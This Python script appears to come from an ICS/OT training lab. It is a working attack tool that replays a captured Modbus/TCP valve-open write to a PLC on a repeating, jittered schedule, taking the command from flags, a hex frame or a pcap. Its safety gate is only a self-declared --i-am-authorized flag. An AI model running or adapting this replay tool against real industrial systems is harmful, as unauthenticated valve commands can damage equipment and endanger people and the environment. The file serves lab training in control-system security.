#!/usr/bin/env python3
"""Scheduled Modbus/TCP replay demonstrator (Scenario 11).

Re-issues a previously captured valve-open write over fresh, valid TCP sessions
on a schedule -- the "little scheduler" that turns a one-off write into the
"replayed repeatedly" behaviour the scenario describes. Each replay opens a new
TCP connection (like a looped mbpoll / tcpliveplay), sends the exact decoded
command and reads the PLC's echo response.

Three ways to specify what to replay, cheapest first:

  1. Decoded command flags (from Wireshark: FC / address / value)::

        --func coil --address 5 --value on          # FC05 valve-open

  2. A raw captured Modbus/TCP frame as hex (--frame). The MBAP header is
     re-stamped with a fresh transaction id, but the write PDU is replayed
     byte-for-byte -- a true application-layer replay of captured bytes.

  3. A pcap containing the captured session (--pcap). Requires scapy; the
     first Modbus write to :502 is extracted and replayed. Optional.

Scheduler controls: --interval, --jitter, --count, --duration, --once.

SAFETY: replayed valve commands actuate real valves. This tool refuses a
non-loopback target unless you pass --i-am-authorized, and prints the target
before every run. Isolated, authorized lab use only.
"""

from __future__ import annotations

import argparse
import ipaddress
import random
import socket
import struct
import sys
import time

import modbus_tcp as mb


# --- Building the frame to replay ----------------------------------------
def frame_from_flags(func, address, value, unit):
    if func == "coil":
        on = str(value).lower() in ("1", "on", "true", "open", "yes")
        return mb.build_write_single_coil(address, on, unit_id=unit), {
            "func_name": "WRITE_SINGLE_COIL", "address": address,
            "value": 1 if on else 0}
    else:  # register
        return mb.build_write_single_register(address, int(value), unit_id=unit), {
            "func_name": "WRITE_SINGLE_REGISTER", "address": address,
            "value": int(value) & 0xFFFF}


def frame_from_hex(hexstr, unit):
    """Rebuild a frame from a captured one, re-stamping only the MBAP header.

    Accepts either a full MBAP+PDU frame or a bare PDU. The write PDU is kept
    intact -- that is the captured command being replayed.
    """
    raw = bytes.fromhex(hexstr.replace(" ", "").replace(":", ""))
    # Heuristic: a full frame starts with a 7-byte MBAP whose bytes 2-3 are the
    # protocol id (0x0000). If so, strip the header and keep the PDU + unit.
    if len(raw) >= 8 and raw[2] == 0 and raw[3] == 0:
        _, uid, pdu = _split_frame(raw)
        unit = uid
    else:
        pdu = raw
    decoded = mb.decode_write_pdu(pdu)
    if decoded is None:
        raise SystemExit("error: --frame does not contain a supported Modbus write (FC05/FC06)")
    return mb.build_mbap(0, unit, pdu), decoded


def _split_frame(raw):
    tid, pid, length, uid = struct.unpack(">HHHB", raw[:7])
    pdu = raw[7:7 + length - 1]
    return tid, uid, pdu


def frame_from_pcap(path, unit):
    try:
        from scapy.all import rdpcap, TCP, Raw  # noqa: F401
    except Exception:
        raise SystemExit("error: --pcap needs scapy (pip install scapy). "
                         "Or decode the write in Wireshark and use --func/--address/--value.")
    from scapy.all import rdpcap, TCP, Raw
    for pkt in rdpcap(path):
        if TCP in pkt and Raw in pkt and (pkt[TCP].dport == 502 or pkt[TCP].sport == 502):
            payload = bytes(pkt[Raw].load)
            if len(payload) >= 8 and payload[2] == 0 and payload[3] == 0:
                _, uid, pdu = _split_frame(payload)
                decoded = mb.decode_write_pdu(pdu)
                if decoded is not None:
                    return mb.build_mbap(0, uid, pdu), decoded
    raise SystemExit("error: no Modbus write (FC05/FC06) to :502 found in pcap")


def restamp_tid(frame, tid):
    """Return the frame with a fresh transaction id in the MBAP header."""
    return struct.pack(">H", tid & 0xFFFF) + frame[2:]


# --- The replay ----------------------------------------------------------
def send_once(host, port, frame, timeout=3.0):
    """Open a fresh TCP session, send the write, read the response. Returns
    the source port used (fresh each time, like a looped mbpoll)."""
    with socket.create_connection((host, port), timeout=timeout) as sock:
        src_port = sock.getsockname()[1]
        sock.sendall(frame)
        try:
            sock.settimeout(timeout)
            mb.recv_frame(sock)  # read + discard the echo response
        except (socket.timeout, mb.ModbusError, OSError):
            pass
        return src_port


def is_loopback(host):
    try:
        return ipaddress.ip_address(socket.gethostbyname(host)).is_loopback
    except Exception:
        return host in ("localhost", "127.0.0.1", "::1")


def run(args):
    if args.pcap:
        frame, decoded = frame_from_pcap(args.pcap, args.unit)
    elif args.frame:
        frame, decoded = frame_from_hex(args.frame, args.unit)
    else:
        frame, decoded = frame_from_flags(args.func, args.address, args.value, args.unit)

    print("=" * 68)
    print(" Modbus/TCP REPLAY  (authorized ICS/OT training lab only)")
    print("=" * 68)
    print(f" target      : {args.target}:{args.port}  unit={args.unit}")
    print(f" replaying   : {decoded['func_name']} addr={decoded['address']} "
          f"value={decoded['value']}")
    print(f" frame (hex) : {frame.hex()}")
    if args.once:
        print(" schedule    : single shot")
    else:
        sched = f" schedule    : every {args.interval}s"
        if args.jitter:
            sched += f" (+/-{args.jitter}s jitter)"
        if args.count:
            sched += f", {args.count} times"
        if args.duration:
            sched += f", for {args.duration}s"
        print(sched)
    print(f" mode        : {'DRY-RUN (nothing sent)' if args.dry_run else 'LIVE'}")
    print("=" * 68, flush=True)

    if not args.dry_run and not is_loopback(args.target) and not args.i_am_authorized:
        raise SystemExit(
            "\nREFUSING: target is not loopback. Replaying valve commands "
            "actuates real equipment.\nRe-run with --i-am-authorized only in an "
            "isolated lab you are authorized to test.")

    n = 0
    start = time.monotonic()
    try:
        while True:
            n += 1
            tid = random.randint(1, 0xFFFF)
            stamped = restamp_tid(frame, tid)
            ts = time.strftime("%H:%M:%S")
            if args.dry_run:
                print(f"[{ts}] replay #{n}  (dry-run, would send tid={tid})", flush=True)
            else:
                try:
                    src_port = send_once(args.target, args.port, stamped, args.timeout)
                    print(f"[{ts}] replay #{n}  sent tid={tid} from src_port={src_port}",
                          flush=True)
                except OSError as exc:
                    print(f"[{ts}] replay #{n}  FAILED: {exc}", flush=True)

            if args.once:
                break
            if args.count and n >= args.count:
                break
            if args.duration and (time.monotonic() - start) >= args.duration:
                break

            delay = args.interval
            if args.jitter:
                delay += random.uniform(-args.jitter, args.jitter)
            time.sleep(max(0.0, delay))
    except KeyboardInterrupt:
        print("\n[!] stopped by operator", flush=True)

    if args.restore and not args.dry_run and decoded["func_name"] == "WRITE_SINGLE_COIL":
        print("[*] restore: commanding valve CLOSED to return to baseline", flush=True)
        try:
            close_frame = mb.build_write_single_coil(decoded["address"], False, unit_id=args.unit)
            send_once(args.target, args.port, close_frame, args.timeout)
        except OSError as exc:
            print(f"[!] restore failed: {exc}", flush=True)

    print(f"[done] {n} replay attempt(s)", flush=True)
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default="127.0.0.1", help="PLC IP/host")
    ap.add_argument("--port", type=int, default=5020, help="Modbus/TCP port (real PLC: 502)")
    ap.add_argument("--unit", type=int, default=1, help="Modbus unit / slave id")

    src = ap.add_argument_group("what to replay (choose one)")
    src.add_argument("--func", choices=["coil", "register"], default="coil")
    src.add_argument("--address", type=int, default=5, help="coil/register address (valve coil %%M5)")
    src.add_argument("--value", default="on", help="coil on/off or register integer")
    src.add_argument("--frame", help="captured Modbus frame or PDU as hex")
    src.add_argument("--pcap", help="pcap to extract the first Modbus write from (needs scapy)")

    sch = ap.add_argument_group("scheduler")
    sch.add_argument("--interval", type=float, default=2.0, help="seconds between replays")
    sch.add_argument("--jitter", type=float, default=0.0, help="+/- random seconds on interval")
    sch.add_argument("--count", type=int, default=0, help="stop after N replays (0 = unlimited)")
    sch.add_argument("--duration", type=float, default=0.0, help="stop after N seconds (0 = unlimited)")
    sch.add_argument("--once", action="store_true", help="send exactly one replay")

    ap.add_argument("--timeout", type=float, default=3.0, help="per-connection timeout")
    ap.add_argument("--dry-run", action="store_true", help="print frames without sending")
    ap.add_argument("--restore", action="store_true", help="command valve closed on exit")
    ap.add_argument("--i-am-authorized", action="store_true",
                    help="required to target a non-loopback host")
    return run(ap.parse_args(argv))


if __name__ == "__main__":
    sys.exit(main())
